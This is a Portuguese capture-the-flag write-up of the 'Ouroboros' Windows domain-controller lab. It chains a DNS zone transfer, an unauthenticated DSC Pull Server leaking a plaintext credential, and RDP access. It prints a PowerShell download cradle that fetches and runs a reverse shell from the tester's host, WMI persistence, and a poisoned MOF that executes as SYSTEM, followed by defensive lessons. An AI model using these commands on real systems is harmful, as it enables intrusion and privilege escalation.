# Ouroboros — DSC Pull Server a credencial, e envenenamento de MOF a SYSTEM

| Campo | Valor |
| --- | --- |
| Plataforma | Hacking Club |
| Máquina | Ouroboros (`MGMT01` / `ouroboros.hc`) |
| Tipo | CTF Windows / Active Directory |
| Data do teste | 26 de novembro de 2026 |
| Resultado | Flag de usuário (`svc_mgmt`) e flag de root (`SYSTEM`) |

> **Spoilers:** este writeup descreve a cadeia completa de exploração, do acesso anônimo até `SYSTEM`. Flags, senhas, chaves e tokens foram ocultados.

## Ambiente de teste

O Kali estava conectado à VPN da Hacking Club. O IP temporário do alvo aparece abaixo como `<IP_DA_MAQUINA>` e o IP do testador na VPN como `<IP_DO_TESTADOR>`. A resolução de `ouroboros.hc` exigiu uma entrada em `/etc/hosts`, já que o DNS da VPN não resolvia o domínio interno:

```bash
echo "<IP_DA_MAQUINA> mgmt01.ouroboros.hc ouroboros.hc" | sudo tee -a /etc/hosts
```

## Reconhecimento

A varredura mostrou o conjunto típico de um Domain Controller mais um serviço web atípico em `8080`: DNS (`53`), Kerberos (`88`), `135`, `139`, SMB (`445`, *signing* obrigatório), `464`, `3269`, RDP (`3389`), IIS/ASP.NET (`8080`) e RPC dinâmico. A identificação por SMB/LDAP confirmou:

```text
Target_Name:          OUROBOROS
NetBIOS_Computer_Name: MGMT01
DNS_Domain_Name:      ouroboros.hc
Product_Version:      10.0.17763 (Windows Server 2019 Datacenter)
```

### Transferência de zona DNS

```bash
dig @<IP_DA_MAQUINA> ouroboros.hc AXFR
```

Além dos registros SRV padrão de DC, a transferência de zona revelou um registro **TXT de descoberta de DSC**, apontando para um PowerShell DSC Pull Server no IIS:

```text
_dsc._tcp.ouroboros.hc. 3600 IN TXT "endpoint=http://MGMT01.ouroboros.hc:8080/PSDSCPullServer.svc"
```

## Acesso inicial — credencial no MOF do DSC

O endpoint OData do Pull Server respondia **anonimamente**. A coleção `Configurations` listou um identificador de configuração e o caminho de um arquivo MOF, também baixável sem autenticação:

```bash
curl -s http://mgmt01.ouroboros.hc:8080/PSDSCPullServer.svc/Configurations
curl -s http://mgmt01.ouroboros.hc:8080/Configuration/<ID_DA_CONFIGURACAO>.mof
```

O MOF continha uma instância `MSFT_Credential` em texto claro:

```mof
instance of MSFT_Credential as $MSFT_Credential1ref
{
    Password = "[REDACTED]";
    UserName = "OUROBOROS\\svc_mgmt";
};
```

**Credencial obtida:** `OUROBOROS\svc_mgmt` : `[REDACTED]` (CWE-306 autenticação ausente + CWE-312 credencial em texto claro).

## Flag de usuário — RDP

A conta `svc_mgmt` não é administradora (sem acesso a `ADMIN$`/`C$`), mas o GPO do DC concede RDP (`SeRemoteInteractiveLogonRight`) ao SID dela. A sessão foi aberta em ambiente headless (Xvfb + `xfreerdp3`) e uma shell de texto foi obtida pela caixa **Executar**, com um *download cradle* de reverse shell PowerShell hospedada no testador:

```text
powershell -NoP -W Hidden -C "IEX(New-Object Net.WebClient).DownloadString('http://<IP_DO_TESTADOR>:8000/rs.ps1')"
```

> A shell disparada pela sessão RDP morre no logoff. Para persistir, foi criada uma segunda shell **destacada** via WMI (`Invoke-CimMethod Win32_Process Create`), cujo processo pai é o `WmiPrvSE` — sobrevive ao fim da sessão.

A flag de usuário foi lida em `C:\Users\svc_mgmt\Desktop\user.txt`; seu valor fica **[REDACTED]** neste writeup.

## Escalação a SYSTEM — envenenamento da configuração DSC

### Enumeração

`svc_mgmt` tinha apenas `Users` + `Remote Desktop Users`, sem `SeImpersonate`/`SeBackup`/`SeDebug`. No AD não havia ACL abusável, ADCS, Kerberoast/AS-REP, e o DCSync estava negado. O vetor estava no host, na pasta de um agente local:

```text
C:\ProgramData\StingOps\
├── dsc_sync.ps1                 (SYSTEM/Admins — não legível)
├── mof\<ID_DA_CONFIGURACAO>.mof
└── dsc\localhost.mof + sync.log (log escrito por SYSTEM a cada ~60s)
```

O `sync.log` registrava um erro de WinRM a cada minuto, mas isso era **ruído**: a aplicação da configuração é local (`Start-DscConfiguration`), não via WinRM.

A tarefa agendada `StingOps-DSC-Sync` roda como `SYSTEM`. Ela não aparece para `svc_mgmt` (`Get-ScheduledTask`/`schtasks` a ocultam por ACL); foi identificada observando que o `powershell.exe` recorrente tinha como pai o `svchost` que hospeda o serviço **Schedule**. O script copia o MOF de `mof\` para uma área de *staging* e o aplica com `Start-DscConfiguration -Wait -Force`; o LCM executa o recurso `MSFT_ScriptResource` como `NT AUTHORITY\SYSTEM`.

### Permissão que fecha a cadeia

```powershell
icacls "C:\ProgramData\StingOps\mof\<ID_DA_CONFIGURACAO>.mof"
# OUROBOROS\svc_mgmt:(I)(M)   <- Modify herdado (CWE-732)
```

> Detalhe importante: o arquivo gravável é o do diretório **`mof\`**. O `dsc\localhost.mof` é somente leitura — testar apenas nele leva a conclusão errada.

### MOF malicioso

O MOF servido foi sobrescrito por um `MSFT_ScriptResource` cujo `SetScript` grava uma prova de execução e copia a flag de root para um caminho legível:

```mof
instance of MSFT_ScriptResource as $s
{
    ResourceID = "[Script]Shell";
    GetScript  = "return @{}";
    TestScript = "return $false";          // força o SetScript
    SetScript  = "whoami | Out-File C:\\Users\\Public\\proof.txt -Force; Copy-Item 'C:\\Users\\Administrator\\Desktop\\root.txt' 'C:\\Users\\Public\\flag.txt' -Force -ErrorAction SilentlyContinue";
    ModuleName = "PSDesiredStateConfiguration";
    ModuleVersion = "1.0";
    ConfigurationName = "MGMT01-BaseConfig";
};

instance of OMI_ConfigurationDocument
{
    Version="2.0.0"; MinimumCompatibleVersion="1.0.0";
    CompatibleVersionAdditionalProperties={"Omi_BaseResource:ConfigurationName"};
    Name="MGMT01-BaseConfig";
};
```

```powershell
Invoke-WebRequest -UseBasicParsing 'http://<IP_DO_TESTADOR>:8000/poison.mof' `
  -OutFile 'C:\ProgramData\StingOps\mof\<ID_DA_CONFIGURACAO>.mof'
```

No ciclo seguinte da tarefa (~1 minuto), a execução como `SYSTEM` foi confirmada e a flag de root copiada:

```text
C:\Users\Public\proof.txt -> nt authority\system
C:\Users\Public\flag.txt  -> [REDACTED]
```

A flag de root (`C:\Users\Administrator\Desktop\root.txt`) fica **[REDACTED]** neste writeup.

## Cadeia resumida

```text
AXFR público → registro TXT _dsc._tcp → DSC Pull Server na 8080
  → coleção Configurations sem autenticação → MOF com credencial em texto claro [REDACTED]
  → RDP como svc_mgmt → flag de usuário [REDACTED]
  → tarefa SYSTEM StingOps-DSC-Sync aplica C:\ProgramData\StingOps\mof\*.mof pelo LCM
  → svc_mgmt tem Modify no MOF → SetScript malicioso → execução como SYSTEM → flag de root [REDACTED]
```

## Lições aprendidas

- Restringir transferências de zona DNS a servidores secundários autorizados; remover o registro TXT `_dsc` se não for necessário.
- Autenticar o DSC Pull Server e nunca servir MOF com credencial em texto claro; se o DSC precisa de credencial, usar `CertificateFile`/`CertificateThumbprint` em vez de `PSDSCAllowPlainTextPassword`.
- Não conceder RDP a conta de serviço em um Domain Controller.
- Tratar o diretório de configuração consumido por um agente `SYSTEM` como superfície privilegiada: a ACL de `C:\ProgramData\StingOps\mof` não deve conceder `Modify` a `Users`, e o *storage* do LCM deve ficar fora de caminho gravável por contas comuns.
